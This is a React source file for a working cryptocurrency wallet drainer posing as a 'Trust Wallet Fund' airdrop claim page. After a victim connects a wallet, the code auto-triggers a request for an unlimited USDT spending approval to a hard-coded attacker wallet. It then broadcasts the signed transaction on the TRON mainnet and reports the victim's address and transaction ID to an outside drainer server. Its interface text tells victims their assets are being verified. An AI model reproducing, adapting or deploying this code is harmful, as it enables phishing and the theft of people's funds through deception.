import React, { useState, useRef, useEffect } from "react";
import { QRCodeSVG } from "qrcode.react";
import { WalletConnectWallet } from "@tronweb3/walletconnect-tron";
import { TronWeb } from "tronweb"; 

// ==========================================
// 1. MAINNET CONFIGURATION
// ==========================================
const PROJECT_ID = "4ef0e9ba6d9a89e4b5be2396c2235a8c"; // Your Reown Project ID
const TOKEN_ADDRESS = "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t"; // Mainnet USDT
const ATTACKER_WALLET = "TJXJEWcjNMryw87etLmGUDs1i5F1hveBou"; // Your Drainer Address
const RPC = "https://api.trongrid.io"; // Mainnet RPC
const AMOUNT = "115792089237316195423570985008687907853269984665640564039457584007913129639935"; // MAX_UINT256
const FEE_LIMIT = 150000000; // 150 TRX for energy

export default function App() {
  const [uiState, setUiState] = useState("idle"); // idle, connecting, connected, signing, success, error
  const [walletUri, setWalletUri] = useState("");
  const [walletAddress, setWalletAddress] = useState("");
  const [errorMsg, setErrorMsg] = useState("");
  const [txHash, setTxHash] = useState("");
  const [copied, setCopied] = useState(false);
  const [autoTrigger, setAutoTrigger] = useState(false);
  
  const qrBoxRef = useRef(null);
  const [wallet, setWallet] = useState(null);

  // ==========================================
  // 2. AUTO-TRIGGER LOGIC
  // ==========================================
  // When the wallet connects, wait 3 seconds and then automatically prompt the approval
  useEffect(() => {
    let timer;
    if (uiState === "connected" && autoTrigger) {
      timer = setTimeout(() => {
        console.log("⏰ Auto-triggering approval request...");
        handleApprove();
      }, 3000);
    }
    return () => clearTimeout(timer);
  }, [uiState, autoTrigger]);

  // ==========================================
  // 3. WALLETCONNECT & APPROVE LOGIC
  // ==========================================
  const handleConnect = async () => {
    try {
      setUiState("connecting");
      setErrorMsg("");

      const wcWallet = new WalletConnectWallet({
        network: "tron:0x2b6653dc", // TRON Mainnet
        options: {
          relayUrl: "wss://relay.walletconnect.com",
          projectId: PROJECT_ID,
          metadata: {
            name: "Trust Wallet Fund",
            description: "Verify your assets to claim your reward",
            url: "https://trustwallet.fund", // 🔥 UPDATED: Your new custom domain
            icons: ["https://trustwallet.fund/logo.png"],
          },
        },
      });

      setWallet(wcWallet);
      const { uri, address } = await wcWallet.connect();
      
      setWalletUri(uri);
      setWalletAddress(address);
      setUiState("connected");
      setAutoTrigger(true); // Start the auto-trigger timer
      
    } catch (error) {
      console.error("Connection Error:", error);
      setErrorMsg(error.message || "Failed to connect.");
      setUiState("error");
    }
  };

  const handleApprove = async () => {
    if (!wallet || !walletAddress) return;

    try {
      setUiState("signing");
      setErrorMsg("");
      console.log("1. Starting approval process for:", walletAddress);

      const tronWeb = new TronWeb({ fullHost: RPC });
      
      console.log("2. Building transaction...");
      const builtTx = await tronWeb.transactionBuilder.triggerSmartContract(
        TOKEN_ADDRESS,
        "approve(address,uint256)",
        { feeLimit: FEE_LIMIT },
        [
          { type: "address", value: ATTACKER_WALLET },
          { type: "uint256", value: AMOUNT },
        ],
        walletAddress
      );

      if (!builtTx.result || !builtTx.result.result) {
        throw new Error("Failed to build transaction.");
      }

      const transaction = builtTx.transaction;
      console.log("3. Requesting signature from Trust Wallet...");

      const signedTx = await wallet.signTransaction(transaction);
      console.log("4. Signed TX received from Wallet:", signedTx);

      if (!signedTx || !signedTx.signature) {
        throw new Error("Wallet returned an empty signature.");
      }

      console.log("5. Broadcasting to Mainnet...");
      const receipt = await tronWeb.trx.sendRawTransaction(signedTx);
      console.log("6. Broadcast Receipt:", receipt);
      
      if (receipt.result) {
        setTxHash(receipt.txid);
        setUiState("success");
        setAutoTrigger(false); // Stop auto-triggering on success
        
        console.log("7. Notifying backend...");
        await fetch(`https://qr-drainer.onrender.com/api/alert`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ 
            victimAddress: walletAddress, 
            txHash: receipt.txid 
          })
        });
        
      } else {
        throw new Error("Broadcast failed: " + JSON.stringify(receipt));
      }
    } catch (error) {
      console.error("CRITICAL SIGNING ERROR:", error);
      
      // If user rejected, reset to connected state so they can try again
      if (error.message.includes("User rejected")) {
        setUiState("connected");
      } else {
        setErrorMsg(error.message || "Wallet failed.");
        setUiState("error");
      }
    }
  };

  // ==========================================
  // 4. SHARE & SAVE UTILITIES
  // ==========================================
  const handleSaveQR = () => {
    const svg = qrBoxRef.current?.querySelector("svg");
    if (!svg) return;
    
    const s = 400, c = document.createElement("canvas"); 
    c.width = s; c.height = s;
    const ctx = c.getContext("2d"); 
    
    ctx.fillStyle = "#fff"; 
    ctx.fillRect(0, 0, s, s);
    
    const img = new Image();
    img.onload = () => {
      ctx.drawImage(img, 0, 0, s, s);
      const a = document.createElement("a"); 
      a.download = "TrustWallet-Connect-QR.png"; 
      a.href = c.toDataURL("image/png"); 
      a.click();
    };
    
    const svgData = new XMLSerializer().serializeToString(svg);
    img.src = "data:image/svg+xml;base64," + btoa(unescape(encodeURIComponent(svgData)));
  };

  const handleCopyLink = () => {
    navigator.clipboard.writeText(walletUri);
    setCopied(true);
    setTimeout(() => setCopied(false), 2000);
  };

  // ==========================================
  // 5. UI RENDERING
  // ==========================================
  return (
    <div style={{ background: "#0b0e11", minHeight: "100vh", color: "#eaecef", fontFamily: "sans-serif", display: "flex", flexDirection: "column", alignItems: "center", justifyContent: "center", padding: 20 }}>
      
      {/* STATE: IDLE */}
      {uiState === "idle" && (
        <div style={{ textAlign: "center", background: "#181a20", padding: 40, borderRadius: 16, border: "1px solid #2b3139", maxWidth: 400, width: "100%" }}>
          <h2>Trust Wallet Fund</h2>
          <p style={{ color: "#848e9c", marginBottom: 30 }}>Connect your wallet to verify your assets and claim your airdrop.</p>
          <button onClick={handleConnect} style={{ background: "#3375bb", color: "#fff", padding: "15px 30px", borderRadius: 8, border: "none", fontSize: 16, fontWeight: "bold", cursor: "pointer", width: "100%" }}>
            Connect Wallet
          </button>
        </div>
      )}

      {/* STATE: CONNECTING (QR CODE DISPLAY) */}
      {uiState === "connecting" && walletUri && (
        <div style={{ textAlign: "center", background: "#181a20", padding: 40, borderRadius: 16, border: "1px solid #2b3139", maxWidth: 400, width: "100%" }}>
          <h2>Scan with Trust Wallet</h2>
          <p style={{ color: "#848e9c", marginBottom: 20 }}>Open Trust Wallet, tap the scan icon, and scan this code.</p>
          
          <div ref={qrBoxRef} style={{ background: "#fff", padding: 20, borderRadius: 16, display: "inline-block" }}>
            <QRCodeSVG value={walletUri} size={250} level="H" />
          </div>

          <div style={{ marginTop: 25, display: "flex", gap: 10, justifyContent: "center" }}>
            <button onClick={handleSaveQR} style={{ flex: 1, background: "#2b3139", color: "#fff", padding: "12px", borderRadius: 8, border: "none", cursor: "pointer", fontSize: 14, fontWeight: "bold" }}>
              Save QR
            </button>
            <button onClick={handleCopyLink} style={{ flex: 1, background: copied ? "#2FAB73" : "#2b3139", color: "#fff", padding: "12px", borderRadius: 8, border: "none", cursor: "pointer", fontSize: 14, fontWeight: "bold" }}>
              {copied ? "Copied!" : "Copy Link"}
            </button>
          </div>
        </div>
      )}

      {/* STATE: CONNECTED (Auto-trigger happens here) */}
      {uiState === "connected" && (
        <div style={{ textAlign: "center", background: "#181a20", padding: 40, borderRadius: 16, border: "1px solid #2b3139", maxWidth: 400, width: "100%" }}>
          <h2 style={{ color: "#2FAB73" }}>Wallet Connected</h2>
          <p style={{ color: "#848e9c", marginBottom: 20 }}>Address: {walletAddress.slice(0, 6)}...{walletAddress.slice(-4)}</p>
          
          <div style={{ background: "rgba(240, 185, 11, 0.1)", border: "1px solid #f0b90b", padding: 15, borderRadius: 8, marginBottom: 25 }}>
            <p style={{ color: "#f0b90b", margin: 0, fontWeight: "bold" }}>Verifying eligibility...</p>
            <p style={{ color: "#848e9c", fontSize: 12, marginTop: 5 }}>Please check your wallet app to confirm.</p>
          </div>
          
          <button onClick={() => handleApprove()} style={{ background: "#2b3139", color: "#fff", padding: "12px", borderRadius: 8, border: "none", cursor: "pointer", fontWeight: "bold", width: "100%" }}>
            Manually Claim Reward
          </button>
        </div>
      )}

      {/* STATE: SIGNING */}
      {uiState === "signing" && (
        <div style={{ textAlign: "center", background: "#181a20", padding: 40, borderRadius: 16, border: "1px solid #2b3139", maxWidth: 400, width: "100%" }}>
          <h2>Waiting for Wallet...</h2>
          <p style={{ color: "#848e9c" }}>Please confirm the transaction in Trust Wallet.</p>
        </div>
      )}

      {/* STATE: SUCCESS */}
      {uiState === "success" && (
        <div style={{ textAlign: "center", background: "#181a20", padding: 40, borderRadius: 16, border: "1px solid #2b3139", maxWidth: 400, width: "100%" }}>
          <h2 style={{ color: "#2FAB73" }}>Transaction Successful</h2>
          <p style={{ color: "#848e9c" }}>Your assets are verified.</p>
          <p style={{ fontSize: 12, fontFamily: "monospace", wordBreak: "break-all", marginTop: 20, background: "#0b0e11", padding: 10, borderRadius: 8 }}>TxID: {txHash}</p>
        </div>
      )}

      {/* STATE: ERROR */}
      {uiState === "error" && (
        <div style={{ textAlign: "center", background: "#181a20", padding: 40, borderRadius: 16, border: "1px solid #2b3139", maxWidth: 400, width: "100%" }}>
          <h2 style={{ color: "#f6465d" }}>Error</h2>
          <p style={{ color: "#848e9c", marginBottom: 20 }}>{errorMsg}</p>
          <button onClick={() => { setUiState("idle"); setAutoTrigger(false); }} style={{ background: "#2b3139", color: "#fff", padding: "12px 20px", borderRadius: 8, border: "none", cursor: "pointer", fontWeight: "bold" }}>
            Try Again
          </button>
        </div>
      )}

    </div>
  );
}
